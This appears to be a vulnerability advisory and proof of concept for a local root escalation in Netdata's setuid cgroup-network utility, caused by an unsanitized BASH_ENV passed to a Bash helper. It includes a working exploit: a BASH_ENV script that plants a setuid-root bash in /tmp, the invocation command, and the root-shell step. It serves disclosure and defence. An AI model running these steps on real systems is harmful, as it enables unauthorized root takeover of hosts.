# Netdata-cgroup-network-poc
### Summary

A high-severity local privilege escalation vulnerability in Netdata's setuid-root `cgroup-network` utility allows a user in the `netdata` group to execute arbitrary commands as root.

The utility creates its spawn server after calling `setresuid(0, 0, 0)`, then executes a Bash helper with the attacker-controlled environment. By setting `BASH_ENV`, an attacker can make Bash source an arbitrary script as root.

### Vulnerable Versions
The first affected stable Agent release is v1.47.0. The last affected stable release is v2.10.4. The first release containing the environment-isolation fix is v2.11.0.

### Details

The native Netdata installer makes `cgroup-network` setuid root and executable by the `netdata` group:

```sh
chown root:netdata cgroup-network
chmod 4750 cgroup-network
```

This behavior is defined in `netdata-installer.sh`:

```sh
if [ -f "${NETDATA_PREFIX}/usr/libexec/netdata/plugins.d/cgroup-network" ]; then
    run chown "root:${NETDATA_GROUP}" "${NETDATA_PREFIX}/usr/libexec/netdata/plugins.d/cgroup-network"
    run chmod 4750 "${NETDATA_PREFIX}/usr/libexec/netdata/plugins.d/cgroup-network"
fi
```

At startup, `cgroup-network` changes all three user IDs to root before initializing its spawn server:

```c
if (setresuid(0, 0, 0) == -1)
    collector_error("setresuid(0, 0, 0) failed.");

spawn_server = spawn_server_create(
    SPAWN_SERVER_OPTION_EXEC | SPAWN_SERVER_OPTION_CALLBACK,
    NULL,
    spawn_callback,
    argc,
    argv
);
```

The relevant code is in `src/collectors/cgroups.plugin/cgroup-network.c`.

The program constructs an apparently sanitized environment containing only `PATH` and selected `NETDATA_*` variables:

```c
char env_netdata_host_prefix[FILENAME_MAX + 50] = "";
char env_netdata_log_method[FILENAME_MAX + 50] = "";
char env_netdata_log_format[FILENAME_MAX + 50] = "";
char env_netdata_log_level[FILENAME_MAX + 50] = "";
char *environment[] = {
        "PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin",
        env_netdata_host_prefix,
        env_netdata_log_method,
        env_netdata_log_format,
        env_netdata_log_level,
        NULL
};
```

However, this `environment` array is never used.

Instead, `spawn_server_exec()` assigns the complete process environment to the spawn request:

```c
SPAWN_REQUEST request = {
    /* ... */
    .envp = (const char **)environ,
    .argv = argv,
    /* ... */
};
```

This occurs in `src/libnetdata/spawn_server/spawn_server_nofork.c`.

`call_the_helper()` then executes `cgroup-network-helper.sh` through the privileged spawn server:

```c
const char *argv[] = {
    PLUGINS_DIR "/cgroup-network-helper.sh",
    "--pid",
    buffer,
    NULL,
};

si = spawn_server_exec(
    spawn_server,
    nd_log_collectors_fd(),
    0,
    argv,
    NULL,
    0,
    SPAWN_INSTANCE_TYPE_EXEC
);
```

The helper uses Bash:

```bash
#!/usr/bin/env bash
```

For a non-interactive invocation, Bash sources the file named by `BASH_ENV`. The variable is attacker-controlled and is not one of the environment variables removed by the Linux dynamic loader during setuid execution. Because `setresuid(0, 0, 0)` makes the real and effective IDs equal to root before the helper is launched, Bash does not enter its privilege-dropping mode.

Consequently, the `BASH_ENV` file is evaluated as root before the helper's normal commands execute.

The privilege-ordering behavior was introduced by commit:

```text
58b6bfb8280a21d7ed351f058ae8d63ac7079edc
cgroups.plugin: call setresuid before spawn server init (#18694)
```

Repository history shows this commit in releases beginning with v2.0.0. The issue remains present in the inspected v2.10.3 source.

### PoC

Prerequisites:

- Netdata was installed in a configuration where `cgroup-network` is owned by `root:netdata` and has mode `4750`.
- The attacking account is a member of the `netdata` group.
- The filesystem is not mounted with `nosuid`.
- `KUBERNETES_SERVICE_HOST` and `KUBERNETES_SERVICE_PORT` are not set, because their presence disables the helper invocation.

Confirm the vulnerable permissions:

```sh
ls -l /opt/netdata/usr/libexec/netdata/plugins.d/cgroup-network
```

Expected:

```text
-rwsr-x--- 1 root netdata ... cgroup-network
```

Create the injected Bash startup file:

```sh
cat > /tmp/netdata-bash-env <<'EOF'
unset BASH_ENV
cp /bin/bash /tmp/netdata-rootbash
chown root:root /tmp/netdata-rootbash
chmod 4755 /tmp/netdata-rootbash
EOF

chmod 755 /tmp/netdata-bash-env
```

Invoke the setuid utility with the malicious environment:

```sh
env \
  -u KUBERNETES_SERVICE_HOST \
  -u KUBERNETES_SERVICE_PORT \
  BASH_ENV=/tmp/netdata-bash-env \
  /opt/netdata/usr/libexec/netdata/plugins.d/cgroup-network --pid 1
```

Confirm that the payload ran as root:

```sh
ls -l /tmp/netdata-rootbash
```

Expected:

```text
-rwsr-xr-x 1 root root ... /tmp/netdata-rootbash
```

Obtain a root shell:

```sh
/tmp/netdata-rootbash -p
id
```

Expected output includes:

```text
euid=0(root)
```

### Impact

This is a local privilege escalation and arbitrary command execution vulnerability.

Any local attacker able to execute `cgroup-network` principally a user or compromised process running as the `netdata` account or in the `netdata` group can gain unrestricted root privileges. This compromises the confidentiality, integrity, and availability of the entire host.

Package installations that do not mark `cgroup-network` setuid are not exploitable through this path.
